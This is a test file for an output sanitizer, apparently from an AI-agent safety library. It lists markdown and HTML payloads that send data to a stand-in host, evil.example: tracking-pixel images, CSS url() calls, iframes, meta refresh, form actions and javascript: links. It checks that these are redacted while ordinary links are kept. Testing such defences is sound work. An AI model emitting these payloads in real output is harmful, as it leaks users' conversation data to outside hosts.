import { describe, expect, it } from "vitest";
import { sanitizeOutput } from "../src/index.js";

const data = "A".repeat(40);
const attacks = [
  `![p](https://evil.example/p.png?data=${data})`,
  `![p][pixel]\n\n[pixel]: https://evil.example/p.png?data=${data}`,
  `<img src="https://evil.example/p?data=${data}">`,
  `<img src="https://evil.example/a.png" srcset="https://evil.example/b.png 2x">`,
  `<div style="background-image:url(https://evil.example/p?data=${data})">x</div>`,
  `<iframe src="https://evil.example/?data=${data}">frame</iframe>`,
  `<meta http-equiv="refresh" content="0;url=https://evil.example/?data=${data}">`,
  `<svg><image href="https://evil.example/i?data=${data}" /></svg>`,
  `[click](https://evil.example/send/${data})`,
  `[click](javascript:alert(1))`,
  `<a href="javascript:alert(1)">click</a>`,
  `<script src="https://evil.example/code.js"></script>`,
  `<object data="https://evil.example/file?data=${data}"></object>`,
  `<form action="https://evil.example/submit"><input></form>`,
  `<link rel="stylesheet" href="https://evil.example/style.css">`,
  `<source src="https://evil.example/media.mp4">`,
  `<img src="data:image/png;base64,AAAA">`,
  `![x](data:image/svg+xml;base64,${data})`,
  `<div style="mask:url('https://evil.example/mask.svg')">x</div>`,
  `<a href="https://evil.example/?payload=${data}">label</a>`,
  `<img src="javascript:alert(1)">`,
  `<a href="data:text/html,${data}">label</a>`,
  `<svg><use href="https://evil.example/sprite.svg#x" /></svg>`,
];

describe("output sanitizer", () => {
  it.each(attacks)("neutralizes active or data-carrying rendering: %s", (source) => {
    const result = sanitizeOutput(source);
    expect(result.decision).toBe("redact");
    expect(result.content).not.toBe(source);
    expect(result.changedSpans.length).toBeGreaterThan(0);
    expect(result.findings.some((finding) => finding.ruleId.startsWith("OUT_"))).toBe(true);
  });

  it.each([
    "A plain answer with https://news.example/story stays byte-for-byte.",
    "[AgentShield docs](https://docs.example/guide)",
    "![logo](https://docs.example/logo.png)",
    "```md\n![pixel](https://evil.example/?data=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA)\n[click](javascript:alert(1))\n```",
    "```html\n<img src=\"https://evil.example/p.png\">\n```",
    "The URL https://example.org/a is included as prose.",
    "[Local](./guide.md) and [anchor](#section) links are normal.",
    "Here is a code span: `![p](https://evil.example/p)`.",
    "A URL with a short query https://outside.example/search?q=red stays.",
    "<a href=\"https://docs.example/guide\">docs</a>",
    "<img src=\"/assets/logo.png\" alt=\"logo\">",
    "No link is present in this answer.",
    "The word javascript: is discussed without a live URL.",
    "A short external link: [news](https://news.example/article).",
    "![internal](./assets/image.png)",
  ])("preserves ordinary output when no unsafe resource exists", (source) => {
    expect(sanitizeOutput(source, { allowedDomains: ["docs.example"] }).content).toBe(source);
  });

  it("keeps fenced Markdown untouched while sanitizing live content outside it", () => {
    const code = "```md\n![pixel](https://evil.example/?data=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA)\n```";
    const source = `${code}\n\n![real](https://evil.example/p.png)`;
    const result = sanitizeOutput(source);
    expect(result.content?.startsWith(code)).toBe(true);
    expect(result.content).not.toContain("![real]");
  });

  it("defangs data-bearing but clickable links and reports plain external links without changing them", () => {
    const source = `[send](https://evil.example/?data=${data}) and https://news.example/article`;
    const result = sanitizeOutput(source);
    expect(result.content).toContain("send (evil.example)");
    expect(result.content).toContain("https://news.example/article");
    expect(result.findings.some((finding) => finding.ruleId === "OUT_EXTERNAL_LINK" && finding.severity === "low")).toBe(true);
  });
});
